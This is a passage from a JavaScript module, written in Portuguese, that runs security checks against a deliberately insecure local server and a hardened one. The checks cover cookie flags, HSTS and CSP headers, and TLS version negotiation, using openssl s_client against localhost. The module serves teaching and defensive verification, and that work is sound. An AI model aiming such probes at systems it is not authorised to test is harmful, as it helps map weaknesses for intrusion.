      const ok = /;\s*Secure/i.test(linha) && /;\s*HttpOnly/i.test(linha) && /;\s*SameSite=(Lax|Strict)/i.test(linha);
      return { vulneravel: !ok, explicacao: ok ? "sid com Secure, HttpOnly e SameSite" : "falta alguma flag" };
    },
  },
  {
    id: "11h",
    titulo: "Cabeçalhos de segurança",
    tenta: "Sem HSTS, dá para rebaixar a conexão para HTTP; sem CSP, um script injetado roda livremente.",
    fala: "Compare os cabeçalhos: o original não manda nenhuma proteção. O nosso manda HSTS (sempre HTTPS) e uma CSP rígida (só scripts do próprio site).",
    async original(t) {
      const r = await t.http("Resposta do servidor (todos os cabeçalhos)", "GET", `${ALVOS.original.api}/rooms`, {}, { todosCabecalhos: true });
      const tem = Boolean(r.headers["strict-transport-security"]) || Boolean(r.headers["content-security-policy"]);
      return { vulneravel: !tem, explicacao: tem ? "algum cabeçalho presente" : "sem HSTS e sem CSP" };
    },
    async final(t) {
      const { origin, caPath } = ALVOS.final;
      const r = await t.http("Resposta do servidor (todos os cabeçalhos)", "GET", `${origin}/`, { caPath }, { todosCabecalhos: true, destaque: ["strict-transport-security", "content-security-policy"] });
      const ok = Boolean(r.headers["strict-transport-security"]) && Boolean(r.headers["content-security-policy"]);
      return { vulneravel: !ok, explicacao: ok ? "HSTS e CSP presentes" : "falta HSTS ou CSP" };
    },
  },
  {
    id: "11t",
    titulo: "TLS e versões antigas",
    tenta: "Conversar sem criptografia, ou forçar uma versão antiga e quebrável do TLS.",
    fala: "O original nem tem TLS. O nosso aceita só TLS 1.2 e 1.3 e recusa o 1.1, que é obsoleto.",
    async original(t) {
      const r = await run("openssl", ["s_client", "-connect", "127.0.0.1:18000", "-brief"], { input: "", timeoutMs: 8000 });
      const temTls = /BEGIN CERTIFICATE|Protocol version/i.test(r.stdout + r.stderr);
      const saida = (r.stdout + r.stderr).split("\n").slice(0, 4).map((l) => l.replace(/^[0-9A-F]+:error:[0-9A-F]+:SSL routines:/, "")).join("\n");
      t.cmd("Atacante tenta negociar TLS na porta do original", "openssl s_client -connect 127.0.0.1:18000",
        `${saida}\n${temTls ? "" : "→ SEM TLS: o servidor respondeu em HTTP puro (\"wrong version number\")"}`, ["SEM TLS"]);
      return { vulneravel: !temTls, explicacao: temTls ? "a porta fala TLS" : "não há TLS: tudo trafega em claro" };
    },
    async final(t) {
      const { caPath } = ALVOS.final;
      // SECLEVEL=0: o OpenSSL local, por padrão, nem OFERECE TLS 1.1 ("no
      // protocols available"), o que não provaria nada sobre o servidor.
      // Assim o cliente oferece de verdade e quem recusa é o servidor
      // (alerta "protocol version").
      const res = {};
      let recusaDoServidor = false;
      for (const v of ["tls1_1", "tls1_2", "tls1_3"]) {
        const r = await run("openssl", ["s_client", "-connect", "localhost:443", "-servername", "localhost", "-CAfile", caPath, "-brief", `-${v}`, "-cipher", "DEFAULT@SECLEVEL=0"], { input: "", timeoutMs: 8000 });
        const saida = r.stdout + r.stderr;
        res[v] = /Verification: OK|Verify return code: 0/.test(saida);
        if (v === "tls1_1") recusaDoServidor = /alert protocol version/i.test(saida);
        const resumo = saida.split("\n").filter((l) => /Protocol version|Ciphersuite|Verification|alert|no protocols/i.test(l)).slice(0, 3)
          .map((l) => l.replace(/^[0-9A-F]+:error:[0-9A-F]+:SSL routines:/, "")).join("\n");
        t.cmd(`Tenta ${v.replace("tls", "TLS ").replace("_", ".")}`, `openssl s_client -connect localhost:443 -${v}`, `${res[v] ? "ACEITO" : "RECUSADO"}\n${resumo}`, ["ACEITO", "RECUSADO", "alert protocol version"]);
      }
      if (res.tls1_1) return { vulneravel: true, explicacao: "o servidor aceitou TLS 1.1" };
      if (!recusaDoServidor || !res.tls1_2 || !res.tls1_3) return { vulneravel: null, explicacao: `inesperado: ${JSON.stringify({ ...res, recusaDoServidor })}` };
      return { vulneravel: false, explicacao: "TLS 1.2 e 1.3 aceitos; o servidor recusa o 1.1 (alerta protocol version)" };
    },
  },
];

export const ESPERADO = { original: "vulneravel", final: "bloqueado" };
export const ataquePorId = (id) => ATAQUES.find((a) => a.id === id);
